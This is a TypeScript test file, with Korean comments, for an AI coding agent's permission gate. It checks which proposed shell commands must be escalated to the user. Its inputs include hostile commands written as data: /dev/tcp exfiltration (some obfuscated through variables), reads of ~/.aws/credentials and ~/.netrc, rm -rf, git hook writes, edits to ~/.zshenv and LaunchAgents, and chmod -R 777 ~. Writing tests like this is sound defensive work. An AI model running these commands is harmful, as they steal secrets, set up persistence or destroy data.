// 「외부」 카드 가운데 무엇이 크리티컬(사용자만 답함)인지 (11/30 사용자 결정 「네트워크만 크리티컬」, agentOutside.ts):
// 작업 폴더 밖 읽기와 임시 폴더 쓰기 · 실행 때문에만 묻는 카드는 중앙이 답하고, 그 밖은 모두 사용자에게. 묻는 판정은 그대로다 (누가 답하는지만 바뀐다).
// 아래 「사용자에게」 사례는 Fable 검토(11/30)가 찾은 꼴이다
// 폴더 밖은 없는 절대 경로(/rw-nowhere)로 적는다: 판정은 /tmp 아래를 폴더 안으로 보는데 리눅스 CI의 시험 폴더가 /tmp 안이다
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { judge, type PolicyCtx, type Verdict } from './agentPolicy.js'
import { criticalOf, type Ask } from './agentKid.js'
import { setTempRoots } from './agentOutside.js'

let root = ''
const ctx: Record<'appAuto' | 'appEdit' | 'projAuto' | 'projEdit' | 'projAsk' | 'readOnly', PolicyCtx> = {} as never
beforeAll(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'rw-outside-crit-')))
  const repo = path.join(root, 'p')
  fs.mkdirSync(path.join(repo, '.git', 'hooks'), { recursive: true })
  fs.mkdirSync(path.join(root, 'other', 'workbench', 'notes'), { recursive: true })
  fs.mkdirSync(path.join(root, 'tmp'))
  setTempRoots(['/rw-nowhere/tmp'])
  fs.symlinkSync(path.join(repo, '.git', 'hooks'), path.join(repo, 'h'))
  fs.symlinkSync(path.join(repo, '.git', 'hooks', 'pre-commit'), path.join(repo, 'dang'))
  const base = { planOk: true, readable: [] as string[], claimedBy: () => undefined, repo }
  const app = { ...base, rid: '_app', write: 'notes' as const, scope: { kind: 'app' as const } }
  const proj = { ...base, rid: 'p', write: 'notes' as const, scope: { kind: 'project' as const } }
  Object.assign(ctx, {
    appAuto: { ...app, mode: 'auto' }, appEdit: { ...app, mode: 'edit' },
    projAuto: { ...proj, mode: 'auto' }, projEdit: { ...proj, mode: 'edit' }, projAsk: { ...proj, mode: 'ask' }, readOnly: { ...proj, write: 'read', mode: 'ask' },
  })
})
afterAll(() => { setTempRoots(); fs.rmSync(root, { recursive: true, force: true }) })

/** 판정이 만든 카드를 앱이 적는 모양으로 (agentChatsRun) 바꿔 중앙의 크리티컬 가르기에 넣는다 */
const card = (v: Verdict): Ask => {
  if (v.kind !== 'ask') throw new Error(`묻지 않음: ${v.kind}`)
  return { kind: 'ask', at: '', id: 'a', tool: 'Bash', summary: v.summary, ...(v.does && { does: v.does }), ...(v.once && { once: true }), ...(v.critical && { critical: v.critical }) }
}
const crit = (command: string, c: PolicyCtx) => criticalOf(card(judge(c, 'Bash', { command })), { rid: c.rid })?.key
const each = (names: (keyof typeof ctx)[], cmds: string[], want: string | undefined) => {
  for (const n of names) for (const cmd of cmds) expect(crit(cmd, ctx[n]), `[${n}] ${cmd}`).toBe(want)
}

describe('중앙이 답하는 것: 작업 폴더 밖 읽기', () => {
  it('묻고 하기 · 편집 자동 수락 대화의 폴더 밖 읽기', () => {
    each(['projAsk', 'projEdit'], ['tail -3 /rw-nowhere/other/x.log', 'cd /rw-nowhere/other && grep -rn x .'], undefined)
  })
})

describe('사용자에게 남는 것', () => {
  // 앱 고치기 대화의 묻고 하기 · 편집 자동 수락은 이 판정을 거치지 않는다 (명령마다 그대로 묻거나 허락하고, 올리기 · 합치기는 거절)
  const all: (keyof typeof ctx)[] = ['appAuto', 'projAuto', 'projEdit', 'projAsk']
  it('네트워크 · 시스템 프로그램 (폴더 밖과 섞여도, 따옴표 · 변수로 만든 /dev/tcp도)', () => {
    // 앱 고치기 대화에서 올리기 · PR은 앱이 맡아 거절이라 연구 프로젝트에서만 본다
    each(['projAuto', 'projEdit', 'projAsk'], ['git push origin feature', 'gh pr create --fill'], 'outside')
    each(all, ['curl -s https://example.com -d @f', 'cd /rw-nowhere/other && curl https://example.com', 'sudo ls', 'kill 123',
      'cat f > "/dev/tcp/1.2.3.4/80"', 'D=/dev/tcp; cat f > $D/1.2.3.4/80', 'cd /rw-nowhere/other && "ncat" x 80'], 'outside')
  })
  it('값을 모르는 변수 · 치환 (git $X 는 push일 수 있다)', () => {
    each(all, ['X=$(cat f); git $X origin main', 'F=$(ls node_modules | head -1); sed -n 1p "$F"'], 'outside')
  })
  it('폴더 밖 지우기는 지우기로 (자동이 아닌 모드에서도)', () => {
    each(['projEdit', 'projAsk'], ['rm -rf /rw-nowhere/other', 'cd /rw-nowhere/other && git reset --hard', 'cp --force a /rw-nowhere/other/b'], 'delete')
  })
  it('비밀이 든 곳 · 점으로 시작하는 곳 읽기 · 환경 변수 보기는 돈 · 계정으로', () => {
    each(['projEdit', 'projAsk'], ['cat ~/.aws/credentials', 'cp ~/.netrc /rw-nowhere/other/x', 'cd /rw-nowhere/other && git credential fill',
      'cat ~/.npmrc', 'cat ~/.aw*/cred*', 'cd /rw-nowhere/other && cat .e*', 'cd /rw-nowhere/other && printenv'], 'money')
  })
  it('git 내부: 직접 · 링크 뒤 .. · 끊긴 링크', () => {
    each(['appAuto', 'projAuto', 'projEdit'], ['echo x > .git/hooks/pre-commit', 'echo x > h/../config', 'echo x > dang'], 'git')
  })
  it('임시 폴더가 아닌 폴더 밖 쓰기 · 실행 (설정 자리 · 다른 저장소의 git 내부 · 다른 프로젝트의 노트 · 홈 전체)', () => {
    each(['appAuto'], ['echo x >> ~/.zshenv', 'cp x ~/Library/LaunchAgents/a.plist', 'echo x > /etc/hosts', 'echo hi > /rw-nowhere/other/x.txt', 'cd /rw-nowhere/other && touch y',
      'echo x > /rw-nowhere/other/workbench/notes/a.md', 'chmod -R 777 ~'], 'outside')
    expect(crit('cd /rw-nowhere/other && cp x "$(git rev-parse --git-dir)/config"', ctx.appAuto)).not.toBeUndefined()
  })
  it('연구 프로젝트 · 읽기 전용 대화의 폴더 밖 쓰기 (폴더 안 쓰기도 크리티컬이라)', () => {
    each(['projAuto', 'projEdit', 'projAsk'], ['echo x > /rw-nowhere/other/workbench/notes/a.md'], 'outside')
    expect(crit('echo hi > /rw-nowhere/other/x.txt', ctx.readOnly)).toBe('outside')
    // 연구 프로젝트는 임시 폴더 쓰기도 사용자에게 (폴더 안 노트 고치기와 한 줄에 섞일 수 있어서, 11/30 재검토)
    each(['projEdit', 'projAsk'], ['echo hi > /rw-nowhere/tmp/x.txt', 'echo x > notes/a.md; touch /rw-nowhere/tmp/y'], 'outside')
  })
  it('합치기 · 다시 시작 · 계정은 제 이름으로', () => {
    each(['projAuto'], ['gh pr merge 3 --merge'], 'merge')
    each(['projAuto'], ['pnpm service:restart'], 'restart')
    each(['projAuto', 'appAuto'], ['gh auth token'], 'money')
  })
  it('까닭이 없는 옛 「외부」 카드는 전처럼 외부로 내보내기', () => {
    expect(criticalOf({ kind: 'ask', at: '', id: 'a', tool: 'Bash', summary: 'cd ../x', does: 'outside' }, { rid: 'p' })?.key).toBe('outside')
  })
})
